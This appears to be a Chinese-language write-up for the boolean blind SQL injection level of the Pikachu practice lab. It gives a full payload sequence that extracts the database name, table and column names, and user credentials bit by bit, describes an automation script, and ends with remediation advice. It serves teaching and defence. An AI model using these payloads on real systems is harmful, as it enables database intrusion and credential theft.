# boolean 盲注 —— 页面只回答「是 / 否」，就一位一位地问

- **原理**：后端把 `name` 直接拼进 `SELECT ... FROM member WHERE username = '[输入]'`，但页面只有两种反馈：「查到数据」（显示 `your uid` 和 `your email is`）与「您输入的username不存在」。既不回显查询字段内容，也不打印 MySQL 报错。能用的通道只剩真假状态，于是把「猜对没有」写成 SQL 条件，让页面替你回答是或否。
- **条件**：参数拼接未参数化；页面能稳定区分条件真 / 假；无报错回显、无 union 回显位。三者同时成立，才只能走布尔盲注。
- **适用场景**：`where username='$name'` 这类字符型查询，页面只给「有 / 无」两种结果。考点在**固定一个可靠外壳，把每个问题都塞进外壳里问**，然后交给脚本逐位跑。

## 题目信息

| 项目 | 内容 |
| --- | --- |
| 分类 | Pikachu → SQL-Inject → boolean 盲注 |
| 请求方式 | GET，参数 `name`，附加参数 `submit=查询`（页面提示 `what's your username?`） |
| 页面反馈 | 真：显示 `your uid` / `your email is`；假：提示「您输入的username不存在」 |
| 工具 | 浏览器确认基准 → Burp 验证外壳 → Python 脚本批量跑 |
| 目标 | 库名 → 表名 → 字段名 → 数据，全部靠真假判定逐位问出 |

## 页面功能

后端 SQL 大致是：

```sql
SELECT ... FROM member WHERE username = '[用户输入]'
```

页面两处输出 `your uid` 和 `your email is`，显示的是服务端按原逻辑查到的用户记录，内容由数据库决定，**不能承载攻击者自定义的查询结果**，因此仅能作为真假判定的依据。

## 前置知识点

**1. 布尔盲注在做什么**

把「猜对没有」写成 SQL 条件，让页面替你回答是或否：

```text
条件为真 → 查到用户 → 页面显示 your uid / your email is
条件为假 → 查不到   → 提示「您输入的username不存在」
```

例如要问「数据库名第一位是不是 p」，就提交 `allen' and (库名第1位='p') and '1'='1`：有数据说明是 p，不存在就不是，换下一个字符继续。

**2. 问的顺序**

先问长度、再逐位问内容，按 **库名 → 表名 → 字段名 → 数据** 的顺序逐层替换被问对象，即可把数据一位位问出来。手工逐位效率过低，最终用 Python 脚本自动循环发送请求并判断真假。

**3. 为什么只能用布尔盲注**

| 手法 | 依赖条件 | 本关情况 |
| --- | --- | --- |
| `order by` 测列数 | 页面显示 SQL 报错 | 不显示；超列数与条件为假都是「不存在」，无法区分 |
| `union select` 取数据 | 页面显示自定义查询结果 | 只显示原查询用户的字段，union 结果无法展示 |
| `updatexml` 报错注入 | 页面显示 MySQL 报错原文 | 不显示报错 |
| **布尔盲注** | 页面区分条件真 / 假 | **满足** |

另外，不使用 `union` 就无需对齐列数，`order by` 在本关没有意义。

## 测试流程

**步骤 1：确认基准与闭合方式**

输入真实存在的用户名 `allen`，页面显示 `your uid:2` / `your email is: widooa`，确认参数参与数据库查询。随后提交：

```text
allen' and '1'='1
```

页面仍显示 allen，确认使用单引号闭合。

为什么：`allen` 单独查询时后端引号本就成对；一旦要在后面追加自己的条件，就必须补一个 `'` 提前结束字符串，否则整串会被当成用户名查不到。这里用**配平法**（末尾 `'1'='1` 的引号接住原 SQL 剩余引号），不用 `-- ` 注释 —— MySQL 要求 `--` 后必须有空格，末尾空格容易被吞；且本关不显示报错，注释失效时无法区分「语法错」与「条件假」。

**步骤 2：确认真假判定通道**

| 输入 | 页面 | 说明 |
| --- | --- | --- |
| `allen' and '1'='1` | 有数据 | 真 |
| `allen' and '1'='2` | 不存在 | 假 |

`allen` 有数据只证明参数查库，还要补一条假条件确认「追加的条件真被数据库执行」，一真一假才能把页面当作是非判断器。此后固定外壳为：

```text
allen' and [要问的条件] and '1'='1
```

为什么必须带末尾 `and '1'='1`：一是配平原 SQL 末尾落单的引号，否则任何条件都会因语法错误恒返回「不存在」；二是 `'1'='1` 恒真，不改变中间条件的判断结果。

**步骤 3：问数据库名**

先问长度：

```text
allen' and length(database())=N and '1'='1
```

`N` 从 1 递增，命中时库名长度为 N（本关为 **7**）。再逐位问字符：

```text
allen' and ascii(substr(database(),第几位,1))=数字 and '1'='1
```

逐位试出 ASCII 码，得到库名 `pikachu`。

为什么用 `ascii(...)=数字` 而不直接写 `substr(...,1)='p'`：配平外壳内**不能再出现单引号**，否则会提前截断 `'allen'`；数字或 `0x` 十六进制常量可避开引号冲突。为什么先问长度：知道位数才能确定要问几轮。

**步骤 4：问表名**

```text
allen' and length((select table_name from information_schema.tables where table_schema=database() limit 0,1))=N and '1'='1
allen' and ascii(substr((select table_name from information_schema.tables where table_schema=database() limit 0,1),第几位,1))=数字 and '1'='1
```

`information_schema.tables` 是 MySQL 自带的表目录；`table_schema=database()` 限定当前库，不用写 `'pikachu'` 这种带引号的字符串；`limit 0,1` 逐条问第一张、第二张……（`limit 1,1`、`limit 2,1`），直到无结果为止。

实测得出 **5 张表**：`httpinfo`、`member`、`message`、`users`、`xssblind`。

**步骤 5：问字段名**

```text
allen' and length((select column_name from information_schema.columns where table_schema=database() and table_name=0x7573657273 limit 0,1))=N and '1'='1
allen' and ascii(substr((select column_name from information_schema.columns where table_schema=database() and table_name=0x7573657273 limit 0,1),第几位,1))=数字 and '1'='1
```

`information_schema.columns` 记录字段名；`0x7573657273` 是 `users` 的十六进制，同样是为了避开单引号。逐条 `limit` 问出 `users` 表字段：`id`、`username`、`password`、`level`。

**步骤 6：取数据**

```text
allen' and length((select username from users limit 0,1))=N and '1'='1
allen' and ascii(substr((select username from users limit 0,1),第几位,1))=数字 and '1'='1
```

把 `username` 换成 `password` 即取密码。实测得到 username 三条：`admin`、`pikachu`、`test`；password 三条哈希值（敏感数据不在此记录）。

**步骤 7：脚本自动化**

手工逐位需数百次请求，用 Python + requests 编写 `pikachu_blind.py`，核心是循环执行「拼条件 → 发请求 → 检查响应中是否出现 `your email is` → 得到真 / 假」，长度用 `length()` 递增试探，字符用 `ascii(substr())` 二分法（32～126，约 7 次请求确定一个字符）。

为什么能跑通：服务端只接收标准 HTTP 请求，不区分来自浏览器、Burp 还是 Python；脚本中未预置任何答案，全部结果由逐条询问得出。

## Payload

| 目的 | payload（`name=` 之后） | 预期现象 |
| --- | --- | --- |
| 基准 | `allen` | `your uid:2` / `your email is: widooa` |
| 闭合确认 | `allen' and '1'='1` | 仍显示 allen |
| 真探针 | `allen' and '1'='1` | 有数据 |
| 假探针 | `allen' and '1'='2` | 不存在 |
| 库名长度 | `allen' and length(database())=N and '1'='1` | N=7 时有数据 |
| 库名字符 | `allen' and ascii(substr(database(),1,1))=112 and '1'='1` | 112 = `p`，有数据 |
| 表名长度 | `allen' and length((select table_name from information_schema.tables where table_schema=database() limit 0,1))=N and '1'='1` | 命中即长度 |
| 表名字符 | `allen' and ascii(substr((select table_name from information_schema.tables where table_schema=database() limit 0,1),1,1))=N and '1'='1` | 逐位还原表名 |
| 字段名 | `allen' and ascii(substr((select column_name from information_schema.columns where table_schema=database() and table_name=0x7573657273 limit 0,1),1,1))=N and '1'='1` | `users` 的首个字段 |
| 取数据 | `allen' and ascii(substr((select username from users limit 0,1),1,1))=N and '1'='1` | `admin` 的首字符 |

## 操作步骤

1. 浏览器输入 `allen` 记下 `your uid:2` / `widooa`，作为「真」的基准。
2. 提交 `allen' and '1'='1` 与 `allen' and '1'='2`，一真一假确认判定通道。
3. 固定外壳 `allen' and [条件] and '1'='1`，先问 `length(database())`，再逐位问 `ascii(substr(database(),i,1))`。
4. 换对象为 `information_schema.tables`（配 `limit n,1`）逐条问表名，得到 5 张表。
5. 用 `table_name=0x7573657273` 限定 `users`，问出字段 `id` / `username` / `password` / `level`。
6. 对 `select username from users limit n,1` 逐条逐位问，再换 `password` 取哈希。
7. 写脚本：长度递增 + 字符二分，判定依据是响应里是否出现 `your email is`。

## 踩坑记录

1. **把语法错、条件假、用户名不存在混为一谈**：本关四种原因共用一句「不存在」。解决：每次只增加一小段内容，以上一步「有数据」为锚点，哪一步突然变「不存在」，问题就在刚加的那一小段。
2. **`allen' order by 1 -- ` 一直「不存在」**：`--` 后缺少空格，MySQL 不识别为注释。解决：改用配平法，不依赖注释符。
3. **只写 `allen' and length(database())=N`**：末尾落单引号导致语法错，N 猜几都不对。解决：固定套用 `allen' and [条件] and '1'='1`。
4. **在条件里写 `'p'`、`'users'` 等带引号字符串**：破坏外层配平。解决：字符比较用 `ascii(...)=数字`，表名用 `0x` 十六进制，分隔符用 `0x3a`。
5. **多条记录无法一次问出**：布尔通道单次只回答一位真假。解决：用 `limit 0,1`、`limit 1,1` 逐条限定，问到无结果为止。
6. **误以为 `database` 是个要填的值**：`database()` 是返回当前库名的内置函数，它是被问的对象，不是答案。
7. **十六进制表名对不上**：`0x75736572` 解出来是 `user`（4 字节），`users` 的写法是 `0x7573657273`；表名少一个字母就会问不到字段。

## 排错清单

| 现象 | 排查方向 |
| --- | --- |
| 连 `allen' and '1'='1` 都「不存在」 | 外壳不完整，末尾少了 `and '1'='1` 的配平 |
| 所有 N 都「不存在」 | 末尾落单引号造成语法错；补齐配平后再问 |
| 某一轮突然全假 | 刚加的那一小段有问题（多了引号、表名十六进制错、`limit` 越界） |
| 条件里带引号后全假 | 引号截断了 `'allen'`；改 `ascii()=数字` 或 `0x` |
| `limit 0,1` 问到第 n 条都假 | 记录数已到上限，或表名/字段名不对 |
| 表名十六进制写错 | `0x7573657273` = `users`；与 `0x75736572` = `user` 差 1 字节 |
| 手工跑到一半不想跑 | 写脚本：长度递增 + 字符二分（32～126），约 7 次请求定一个字符 |

## 常见疑问与解答

| # | 疑问 / 现象 | 解答 |
| --- | --- | --- |
| 1 | 页面显示 `your uid` / `your email is`，能不能直接当回显位用？ | 不能。那两处显示的是服务端按原逻辑查到的用户记录，内容由数据库决定，无法承载自定义查询结果，只能当真假判定依据 |
| 2 | 为什么用配平法而不是 `-- ` 注释？ | `--` 后必须有空格，地址栏末尾空格容易被吞；本关不显示报错，注释失效时无法区分语法错与条件假，配平法不依赖注释符更稳 |
| 3 | 为什么每条都要带末尾 `and '1'='1`？ | 一是配平原 SQL 末尾落单的引号，否则任何条件都会语法错、恒返回「不存在」；二是恒真，不改变中间条件的判断结果 |
| 4 | 为什么不直接写 `substr(...,1)='p'`？ | 外壳内不能再出现单引号，会提前截断 `'allen'`；改 `ascii(...)=数字` 或 `0x` 十六进制 |
| 5 | 为什么先问长度？ | 知道位数才能确定要问几轮；长度用 `length()` 递增试探，比逐位盲猜省请求 |
| 6 | `database()` 是什么？要不要填库名？ | 它是返回当前库名的内置函数，是被问的对象，不是答案；同理 `table_schema=database()` 不用写 `'pikachu'` |
| 7 | 多条记录怎么问？ | 布尔通道单次只答一位真假，用 `limit 0,1`、`limit 1,1` 逐条限定，问到无结果为止 |
| 8 | 为什么能用 Python 脚本跑？ | 服务端只接收标准 HTTP 请求，不区分来源是浏览器、Burp 还是 Python；脚本里不预置答案，全部结果由逐条询问得出 |
| 9 | 本关为什么不能用 `order by` / `union` / `updatexml`？ | `order by` 要靠报错区分、`union` 要靠结果回显、`updatexml` 要靠报错原文，本关三者都不给，只剩真假状态；不用 `union` 也就无需对齐列数 |

## 原理总结

1. **通道决定手法**：有结果行 → `union`；有报错 → 报错注入；只有真假 → 布尔盲注。本关三种前者都不成立。
2. **外壳要固定**：`allen' and [条件] and '1'='1` 是这关唯一的「容器」，条件只能往里塞，不能破坏外壳。
3. **字符不能带引号**：`ascii()=数字`、`0x` 十六进制是绕开引号冲突的两条标准做法。
4. **先长度后内容，先库后表后字段后数据**：每层用 `limit n,1` 逐条推进，直到问不到为止。
5. **真假判定要有一致基准**：`your email is` 出现 = 真，是脚本的唯一判据。

## 修复方案

1. **参数化查询（首选）**：`mysqli_stmt_bind_param` / PDO 预处理，输入只当数据，条件拼接无从谈起。
2. **转义单引号**：`mysqli_real_escape_string` 处理后再拼接（过渡手段）。
3. **统一错误与无结果文案**：即使无法参数化，也让「语法错」「无记录」「非法输入」返回同一响应，减少可利用的判定差异（治标）。
4. **查询限流与异常监控**：同一 IP 高频 `name` 参数请求（脚本特征明显）应限速、告警。
5. **数据库最小权限**：业务账号不需要读 `information_schema` 的宽权限，降低被逐层枚举的范围。

- **Flag**：`________`
